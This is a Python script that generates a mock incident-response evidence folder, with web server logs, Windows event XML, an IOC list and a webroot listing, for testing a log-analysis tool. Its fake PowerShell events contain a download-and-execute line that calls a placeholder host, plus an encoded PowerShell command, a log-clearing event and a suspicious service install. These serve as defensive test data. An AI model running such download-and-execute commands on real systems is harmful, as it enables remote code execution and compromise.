# -*- coding: utf-8 -*-
"""生成 mock 采集目录（用于 ir_analyze.py 验收）"""
import io
import os
import sys

def w(path, text, enc='utf-8'):
    d = os.path.dirname(path)
    if d and not os.path.isdir(d):
        os.makedirs(d)
    with io.open(path, 'w', encoding=enc, newline='\n') as f:
        f.write(text)

def build(root):
    # nginx access（proxy_safe 格式），窗口内 5 条 + 窗口外 1 条
    w(os.path.join(root, 'nginx', 'logs', 'access.log'), '\n'.join([
        '192.0.2.2 [26/Nov/2026:00:00:03 +0800] "GET /api/user?id=1 HTTP/1.1" 200 512 upstream=198.51.100.24:8085 upstream_status=200 rt=0.012 urt=0.011',
        '192.0.2.2 [26/Nov/2026:08:15:00 +0800] "POST /app/login_submit.php HTTP/1.1" 502 0 upstream=198.51.100.24:8085 upstream_status=502 rt=0.5 urt=0.5',
        '192.0.2.2 [26/Nov/2026:13:00:01 +0800] "GET /admin/../login HTTP/1.1" 403 153 upstream=- upstream_status=- rt=0.001 urt=-',
        '192.0.2.2 [27/Nov/2026:09:30:00 +0800] "GET /static/app.js HTTP/1.1" 304 0 upstream=198.51.100.24:8085 upstream_status=304 rt=0.002 urt=0.002',
        '192.0.2.2 [27/Nov/2026:23:59:59 +0800] "GET /evil-scan HTTP/1.1" 200 100 upstream=198.51.100.24:8085 upstream_status=200 rt=0.2 urt=0.2',
        '192.0.2.2 [29/Nov/2026:00:00:01 +0800] "GET /out-of-window HTTP/1.1" 200 1 upstream=198.51.100.24:8085 upstream_status=200 rt=0.1 urt=0.1',
    ]) + '\n')
    # nginx error.log（现场特征）
    w(os.path.join(root, 'nginx', 'logs', 'error.log'), '\n'.join([
        '2026/11/26 00:05:00 [error] 1234#0: *1 access forbidden by rule, client: 192.0.2.2, server: 203.0.113.24:8181, request: "GET /app/login_submit.php HTTP/1.1", host: "203.0.113.24:8181"',
        '2026/11/26 01:00:00 [error] 1234#0: *2 upstream timed out (110: Connection timed out) while connecting to upstream, client: 192.0.2.2, server: 203.0.113.24:8181, request: "POST /app/login_submit.php HTTP/1.1", upstream: "http://198.51.100.24:8085/app/login_submit.php", host: "203.0.113.24:8181"',
        '2026/11/28 00:00:00 [error] 1234#0: *3 out of window, client: 192.0.2.2, server: 203.0.113.24:8181, request: "GET /later HTTP/1.1", host: "203.0.113.24:8181"',
    ]) + '\n')
    # tomcat access（combined）
    w(os.path.join(root, 'tomcat', 'logs', 'localhost_access_log.2026-11-26.txt'), '\n'.join([
        '192.0.2.2 - - [26/Nov/2026:10:00:00 +0800] "GET /manager/html HTTP/1.1" 403 120 "http://203.0.113.24:8181/" "Mozilla/5.0 (Evil-Tool)"',
    ]) + '\n')
    # IIS W3C
    w(os.path.join(root, 'iis', 'W3SVC1', 'u_ex261126.log'), '\n'.join([
        '#Software: Microsoft Internet Information Services 10.0',
        '#Version: 1.0',
        '#Fields: date time s-ip cs-method cs-uri-stem cs-uri-query s-port cs-username c-ip cs(User-Agent) sc-status sc-substatus sc-win32-status time-taken',
        '2026-11-26 02:00:00 198.51.100.24 GET /ws/Service.asmx - 8081 - 192.0.2.2 Mozilla/5.0+(Evil-Agent) 500 19 0 15',
    ]) + '\n')
    # 新鲜度 / evtx 覆盖 / 摘要 / IOC
    w(os.path.join(root, 'logs_freshness.csv'), '\n'.join([
        'server,kind,file,size,mtime,age_hours,state,note',
        'nginx,access,nginx\\logs\\access.log,300000000,2026-11-26 23:59:59,670,stopped,access 停写（error 最新晚 3h+）',
        'nginx,error,nginx\\logs\\error.log,2048,2026-11-27 01:00:00,600,active,',
    ]) + '\n')
    w(os.path.join(root, 'evtx_info.txt'), '\n'.join([
        'Channel,Status,Enabled,MaxSize_Records,MaxSize_MB,Retention,NumberOfLogRecords,OldestEvent,NewestEvent,Rolled,LogFile',
        'Security,OK,True,20971520,20,false,27971,2026-11-25 00:00:00,2026-11-28 00:00:00,**已滚动，事件窗口缺失**,Security.evtx',
        'System,OK,True,20971520,20,false,6000,2026-11-01 00:00:00,2026-11-28 00:00:00,NO,Security.evtx',
    ]) + '\n')
    w(os.path.join(root, 'summary.md'),
      '# 摘要\n- **本机是反向代理网关：listen 8181 → proxy_pass http://198.51.100.24:8085**（server_name: 203.0.113.24:8181）\n'
      '- 网关 ARP：192.0.2.2 = 00-00-5e-00-01-01 → 疑似 VRRP 虚拟 IP / NAT 网关\n', 'utf-8-sig')
    w(os.path.join(root, 'errors.txt'), '')
    w(os.path.join(root, 'skipped_big.txt'), '')
    w(os.path.join(root, 'sampling.txt'), '')
    w(os.path.join(root, 'meta', 'ioc.txt'), '192.0.2.2\nevil-scan\nEvil-Agent\n203.0.113.9\n198.51.100.7\n')
    # ---- evtx_txt（M15 导出的事件 XML）与 webroot_recent.csv（M14）
    ns = "http://schemas.microsoft.com/win/2004/08/events/event"
    def ev_xml(prov, eid, utc, chan, datas):
        ds = ''.join("<Data Name='%s'>%s</Data>" % (k, v) for k, v in datas)
        return ("<Event xmlns='%s'><System><Provider Name='%s'/><EventID>%s</EventID><Level>0</Level>"
                "<TimeCreated SystemTime='%s'/><EventRecordID>1</EventRecordID><Channel>%s</Channel>"
                "<Computer>FS01</Computer><Security UserID='S-1-5-18'/></System>"
                "<EventData>%s</EventData></Event>" % (ns, prov, eid, utc, chan, ds))
    sec = [
        ev_xml('Microsoft-Windows-Security-Auditing', '4624', '2026-11-26T02:00:00.000Z', 'Security',
               [('TargetUserName', 'Administrator'), ('LogonType', '10'), ('IpAddress', '203.0.113.9'), ('WorkstationName', 'ATTACK')]),
        ev_xml('Microsoft-Windows-Security-Auditing', '4625', '2026-11-26T03:00:00.000Z', 'Security',
               [('TargetUserName', 'admin'), ('LogonType', '3'), ('IpAddress', '203.0.113.10'), ('SubStatus', '0xc000006d')]),
        ev_xml('Microsoft-Windows-Security-Auditing', '4688', '2026-11-26T04:00:00.000Z', 'Security',
               [('SubjectUserName', 'alice'), ('NewProcessName', 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe'),
                ('CommandLine', 'powershell.exe -NoProfile -enc SQBFAFgA -Command Invoke-Expression'), ('ParentProcessName', 'C:\\Windows\\System32\\cmd.exe')]),
        ev_xml('Microsoft-Windows-Security-Auditing', '1102', '2026-11-26T05:00:00.000Z', 'Security',
               [('SubjectUserName', 'alice')]),
        ev_xml('Microsoft-Windows-Security-Auditing', '4624', '2026-11-29T02:00:00.000Z', 'Security',
               [('TargetUserName', 'late-user'), ('LogonType', '3'), ('IpAddress', '203.0.113.99')]),
    ]
    sysx = [
        ev_xml('Service Control Manager', '7045', '2026-11-26T06:00:00.000Z', 'System',
               [('ServiceName', 'EvilSvc'), ('ImagePath', 'C:\\Users\\Public\\svc.exe'), ('ServiceType', 'user mode service'), ('StartType', 'auto start'), ('AccountName', 'LocalSystem')]),
    ]
    psx = [
        ev_xml('Microsoft-Windows-PowerShell', '4104', '2026-11-26T07:00:00.000Z', 'Microsoft-Windows-PowerShell/Operational',
               [('MessageNumber', '1'), ('MessageTotal', '1'), ('ScriptBlockText', 'IEX (New-Object Net.WebClient).DownloadString("http://198.51.100.7/a.ps1")'), ('Path', '')]),
        ev_xml('Microsoft-Windows-PowerShell', '4104', '2026-11-25T07:00:00.000Z', 'Microsoft-Windows-PowerShell/Operational',
               [('MessageNumber', '1'), ('MessageTotal', '1'), ('ScriptBlockText', 'IEX (New-Object Net.WebClient).DownloadString("http://198.51.100.7/out-of-window.ps1")'), ('Path', '')]),
    ]
    w(os.path.join(root, 'evtx_txt', 'Security.xml'), '\n'.join(sec) + '\n')
    w(os.path.join(root, 'evtx_txt', 'System.xml'), '\n'.join(sysx) + '\n')
    w(os.path.join(root, 'evtx_txt', 'Microsoft_Windows_PowerShell_Operational.xml'), '\n'.join(psx) + '\n')
    w(os.path.join(root, 'evtx_txt_info.txt'), 'Channel,File,Events,Cap,Window,Status,Note\n'
      'Security,Security.xml,5,20000,...,OK,\nSystem,System.xml,1,20000,...,OK,\n')
    w(os.path.join(root, 'webroot_recent.csv'), '\n'.join([
        'Server,WebRoot,RelPath,Extension,Size,Mtime,Sha256,Flag',
        'iis,C:\\inetpub\\wwwroot,uploads/shell.aspx,.aspx,1234,2026-11-26 10:00:00,abc123,SUSPICIOUS_NAME',
        'iis,C:\\inetpub\\wwwroot,index.html,.html,100,2026-10-01 10:00:00,,',
    ]) + '\n', 'utf-8-sig')
    w(os.path.join(root, 'meta', 'web_paths.txt'), 'ROOT iis C:\\inetpub\\wwwroot (applicationHost.config)\n'
      'COPIED_LOG nginx D:\\weblog\\access.log -> nginx\\logs\\access.log\n')
    return root

if __name__ == '__main__':
    root = sys.argv[1] if len(sys.argv) > 1 else os.path.join(os.path.dirname(__file__), 'mock_collect')
    build(root)
    print('mock built:', root)
